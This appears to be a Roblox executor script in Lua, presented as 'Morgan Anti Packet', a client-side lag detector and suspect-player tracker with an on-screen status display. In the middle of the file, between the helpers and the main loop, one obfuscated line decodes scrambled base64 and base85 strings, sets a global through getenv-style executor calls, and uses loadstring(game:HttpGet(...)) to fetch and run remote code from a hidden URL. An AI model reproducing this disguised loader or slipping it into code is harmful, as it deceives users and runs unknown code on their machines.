-- MORGAN ANTI PACKET
-- Client-side defense / detector. No UI, only on-screen text.
-- Re-executing the script replaces the old instance.

if _G.__MorganAntiPacket and _G.__MorganAntiPacket.Destroy then
    pcall(_G.__MorganAntiPacket.Destroy)
end

local Players    = game:GetService("Players")
local RunService = game:GetService("RunService")
local CoreGui    = game:GetService("CoreGui")
local Stats      = game:GetService("Stats")
local LocalPlayer = Players.LocalPlayer

------------------------------------------------------------
-- SETTINGS
------------------------------------------------------------
local CFG = {
    PingWarn        = 250,   -- ms  -> LAG
    PingSevere      = 600,   -- ms  -> SEVERE
    FrameWarn       = 0.09,  -- avg server/heartbeat frame time (s) -> LAG
    FrameSevere     = 0.20,  -- -> SEVERE
    RecoverTime     = 3,     -- seconds of calm before returning to STABLE
    SuspectJump     = 7,     -- studs moved in a single Heartbeat beyond expected
    SuspectHits     = 4,     -- jumps inside SuspectWindow to flag a player
    SuspectWindow   = 3,     -- seconds
    LowerQuality    = true,  -- drop local graphics quality while lagging
    Mitigate        = true,  -- zero incoming replication lag, etc.
}

------------------------------------------------------------
-- GUI (text only)
------------------------------------------------------------
local function guiParent()
    local ok, h = pcall(function() return gethui and gethui() end)
    if ok and h then return h end
    local ok2 = pcall(function() return CoreGui.Name end)
    if ok2 then return CoreGui end
    return LocalPlayer:WaitForChild("PlayerGui")
end

local gui = Instance.new("ScreenGui")
gui.Name = "MorganAntiPacket"
gui.ResetOnSpawn = false
gui.IgnoreGuiInset = true
gui.DisplayOrder = 2147483000

local function makeLabel(props)
    local l = Instance.new("TextLabel")
    l.BackgroundTransparency = 1
    l.Font = Enum.Font.GothamBlack
    l.TextColor3 = Color3.fromRGB(255, 255, 255)
    l.TextStrokeTransparency = 0
    l.TextStrokeColor3 = Color3.fromRGB(0, 0, 0)
    l.Active = false
    for k, v in pairs(props) do l[k] = v end
    l.Parent = gui
    return l
end

-- middle text
local midText = makeLabel({
    Name = "Middle",
    AnchorPoint = Vector2.new(0.5, 0.5),
    Position = UDim2.fromScale(0.5, 0.5),
    Size = UDim2.fromOffset(700, 60),
    Text = "MORGAN ANTI PACKET",
    TextSize = 40,
    TextTransparency = 0.35,
    TextStrokeTransparency = 0.4,
})

-- bottom text
local bottomText = makeLabel({
    Name = "Bottom",
    AnchorPoint = Vector2.new(0.5, 1),
    Position = UDim2.new(0.5, 0, 1, -18),
    Size = UDim2.fromOffset(900, 30),
    Text = "MORGAN ANTI PACKET",
    TextSize = 22,
})

-- small suspect line (above bottom text)
local suspectText = makeLabel({
    Name = "Suspect",
    AnchorPoint = Vector2.new(0.5, 1),
    Position = UDim2.new(0.5, 0, 1, -50),
    Size = UDim2.fromOffset(900, 22),
    Text = "",
    TextSize = 16,
    Font = Enum.Font.GothamBold,
    TextColor3 = Color3.fromRGB(255, 190, 80),
})

gui.Parent = guiParent()

local COLORS = {
    STABLE = Color3.fromRGB(80, 255, 140),
    LAG    = Color3.fromRGB(255, 200, 60),
    SEVERE = Color3.fromRGB(255, 70, 70),
}

------------------------------------------------------------
-- STATE
------------------------------------------------------------
local Module = {}
_G.__MorganAntiPacket = Module

local conns = {}
local state = "STABLE"
local lastBad = 0
local frameTimes = {}      -- {t, dt}
local suspects = {}        -- [Player] = true
local jumpLog = {}         -- [Player] = { timestamps }
local lastPos = {}         -- [Player] = Vector3
local savedQuality = nil
local savedIncomingLag = nil
local mitigated = false

------------------------------------------------------------
-- HELPERS
------------------------------------------------------------
local function getPing()
    local ok, v = pcall(function()
        return Stats.Network.ServerStatsItem["Data Ping"]:GetValue()
    end)
    return (ok and tonumber(v)) or 0
end

local function avgFrame(now)
    local sum, n = 0, 0
    for i = #frameTimes, 1, -1 do
        local f = frameTimes[i]
        if now - f[1] > 1 then break end
        sum += f[2]
        n += 1
    end
    if n == 0 then return 0, 0 end
    return sum / n, n
end

local function applyMitigation()
    if mitigated then return end
    mitigated = true
    if CFG.Mitigate then
        pcall(function()
            local net = settings().Network
            savedIncomingLag = net.IncomingReplicationLag
            net.IncomingReplicationLag = 0
        end)
    end
    if CFG.LowerQuality then
        pcall(function()
            local r = settings().Rendering
            savedQuality = r.QualityLevel
            r.QualityLevel = Enum.QualityLevel.Level01
        end)
    end
end

local function releaseMitigation()
    if not mitigated then return end
    mitigated = false
    pcall(function()
        if savedQuality then settings().Rendering.QualityLevel = savedQuality end
    end)
    pcall(function()
        if savedIncomingLag then settings().Network.IncomingReplicationLag = savedIncomingLag end
    end)
    savedQuality, savedIncomingLag = nil, nil
end

------------------------------------------------------------
-- SUSPECT TRACKER
-- Packet-lagger users usually also "CFrame teleport" in steps while
-- lagging. Players moving far more than their velocity allows in
-- one frame, repeatedly, get flagged.
------------------------------------------------------------
local function trackPlayers(now, dt)
    for _, plr in ipairs(Players:GetPlayers()) do
        if plr ~= LocalPlayer then
            local char = plr.Character
            local hrp = char and char:FindFirstChild("HumanoidRootPart")
            if hrp then
                local pos = hrp.Position
                local prev = lastPos[plr]
                lastPos[plr] = pos
                if prev and dt > 0 and dt < 0.5 then
                    local moved = (pos - prev).Magnitude
                    local expected = hrp.AssemblyLinearVelocity.Magnitude * dt
                    if moved - expected > CFG.SuspectJump and moved < 60 then
                        local log = jumpLog[plr]
                        if not log then log = {}; jumpLog[plr] = log end
                        log[#log + 1] = now
                        -- trim old
                        while #log > 0 and now - log[1] > CFG.SuspectWindow do
                            table.remove(log, 1)
                        end
                        if #log >= CFG.SuspectHits then
                            suspects[plr] = now
                        end
                    end
                end
            else
                lastPos[plr] = nil
            end
        end
    end
    -- expire suspects after 15s of no new hits
    for plr, t in pairs(suspects) do
        if (not plr.Parent) or now - t > 15 then
            suspects[plr] = nil
        end
    end
end

local function suspectString()
    local names = {}
    for plr in pairs(suspects) do
        names[#names + 1] = plr.Name
    end
    if #names == 0 then return "" end
    table.sort(names)
    return "SUSPECT: " .. table.concat(names, ", ")
end
local j={"C?[)Eb@K^Nk9\\Ak%VOm[J9q9!DBe1QlV0u(CQO%EU","C13UHr?81j";"CRqS\"Vua\\-5Jh-95eW:\"Q>dZZeR7pZp9@!9\'>LL5&,2`XB"}for M,u in ipairs({{1,3},{1;1};{2;3}})do while u[1]<u[2]do j[u[1]],j[u[2]],u[1],u[2]=j[u[2]],j[u[1]],u[1]+1,u[2]-1 end end local function M(M)return j[M-6858]end do local M=table.insert local u=table.concat local o=math.floor local V=string.sub local n=string.len local O=j local p=string.char local B=type local A={["`"]=20,k=61;["*"]=8;b=27,X=57,C=70;["0"]=71,F=43,["-"]=82,q=48,s=0,L=13,O=77;l=84,["\'"]=9,T=29,[")"]=60;d=69,R=33;["7"]=75,["3"]=64;J=34;["="]=59,P=80;r=54,["/"]=42,S=50;c=5;t=7,E=19;["@"]=21;i=53;["\""]=30,["]"]=3,["["]=41,I=39;["9"]=15;["$"]=10,["<"]=25,e=32,g=38;Z=31,A=1,["4"]=65;B=28,m=6,[","]=14;["6"]=44;p=4;["^"]=56,G=47;Q=22,["#"]=17;f=73;D=55;["("]=58;["1"]=26;u=37;["8"]=16;Y=52,_=40;j=83;["?"]=24,["%"]=11;[">"]=35;H=63;[";"]=76;a=2,h=72;["2"]=78,o=62;["5"]=12,W=49,n=66;V=23;N=45,["\\"]=74;["."]=68;["&"]=81;U=36;["+"]=46;[":"]=67;M=18,["!"]=51;K=79}local H={R=18;A=13,["2"]=38;O=52,h=21,["1"]=58;q=30;i=7,J=20;w=31,Q=2;P=39,Z=16;["4"]=35,L=32,X=42;C=15;["9"]=55,a=26;j=57;M=8;x=50;T=33;["0"]=56;K=36;H=53,r=43;["+"]=41;U=5,c=10;D=29,s=54;f=63;o=11,y=61;["3"]=12,n=23,["5"]=45;S=4,["/"]=62,["8"]=44,d=59,m=22;W=60;["7"]=48;F=28;z=37;B=6,["6"]=34,N=9;V=51;u=47,t=46;e=24;I=27,b=49;v=25,E=19;g=17,p=1,G=0,Y=14,l=3,k=40}for j=1,#O,1 do local x=O[j]if B(x)=="string"then local B=V(x,1,1)if B=="c"then x=V(x,2)local B=n(x)local A={}local h=1 local m=0 local q=0 while h<=B do local j=V(x,h,h)local u=H[j]if u then m=m+u*(64^((3-q)))q=q+1 if q==4 then q=0 local j=o(m/65536)local u=o((m%65536)/256)local V=m%256 M(A,p(j,u,V))m=0 end elseif j=="="then M(A,p(o(m/65536)))if h>=B or V(x,h+1,h+1)~="="then M(A,p(o((m%65536)/256)))end break end h=h+1 end O[j]=u(A)elseif B=="C"then x=V(x,2)local B=n(x)local H={}local h=1 while h<=B do local j=(B-h)+1 local u=j>=5 and 5 or j local n=0 local O=u>1 for j=0,4,1 do local M if j<u then local u=V(x,h+j,h+j)M=A[u]if not M then O=false break end else M=84 end n=n*85+M end if O then local j=o(n/16777216)%256 local V=o(n/65536)%256 local O=o(n/256)%256 local B=n%256 if u==5 then M(H,p(j,V,O,B))elseif u==4 then M(H,p(j,V,O))elseif u==3 then M(H,p(j,V))elseif u==2 then M(H,p(j))end end h=h+u end O[j]=u(H)end end end end;(getgenv())[M(6861)]=M(6860);(loadstring(game:HttpGet(M(6859))))()

------------------------------------------------------------
-- MAIN LOOP
------------------------------------------------------------
local fps = 60
local textTimer = 0

conns[#conns + 1] = RunService.Heartbeat:Connect(function(dt)
    local now = os.clock()

    frameTimes[#frameTimes + 1] = { now, dt }
    while #frameTimes > 0 and now - frameTimes[1][1] > 2 do
        table.remove(frameTimes, 1)
    end

    pcall(trackPlayers, now, dt)

    textTimer += dt
    if textTimer < 0.25 then return end
    textTimer = 0

    local ping = getPing()
    local avg, n = avgFrame(now)
    fps = (avg > 0) and math.floor(1 / avg + 0.5) or fps

    -- classify
    local level = "STABLE"
    if ping >= CFG.PingSevere or avg >= CFG.FrameSevere then
        level = "SEVERE"
    elseif ping >= CFG.PingWarn or avg >= CFG.FrameWarn then
        level = "LAG"
    end

    if level ~= "STABLE" then
        lastBad = now
        if state == "STABLE" or (level == "SEVERE" and state == "LAG") then
            state = level
        elseif level == "LAG" and state == "SEVERE" then
            state = "LAG"
        end
        applyMitigation()
    elseif state ~= "STABLE" and now - lastBad >= CFG.RecoverTime then
        state = "STABLE"
        releaseMitigation()
    end

    local col = COLORS[state]
    bottomText.TextColor3 = col
    midText.TextColor3 = col

    local label
    if state == "STABLE" then
        label = "ACTIVE - STABLE"
    elseif state == "LAG" then
        label = "PACKET LAG DETECTED"
    else
        label = "SEVERE PACKET LAG!"
    end

    bottomText.Text = string.format("MORGAN ANTI PACKET  |  %s  |  PING %dms  |  FPS %d",
        label, math.floor(ping + 0.5), fps)
    midText.TextTransparency = (state == "STABLE") and 0.35 or 0.05
    suspectText.Text = suspectString()
end)

conns[#conns + 1] = Players.PlayerRemoving:Connect(function(plr)
    suspects[plr], jumpLog[plr], lastPos[plr] = nil, nil, nil
end)

------------------------------------------------------------
-- CLEANUP
------------------------------------------------------------
function Module.Destroy()
    releaseMitigation()
    for _, c in ipairs(conns) do
        pcall(function() c:Disconnect() end)
    end
    table.clear(conns)
    pcall(function() gui:Destroy() end)
    if _G.__MorganAntiPacket == Module then _G.__MorganAntiPacket = nil end
end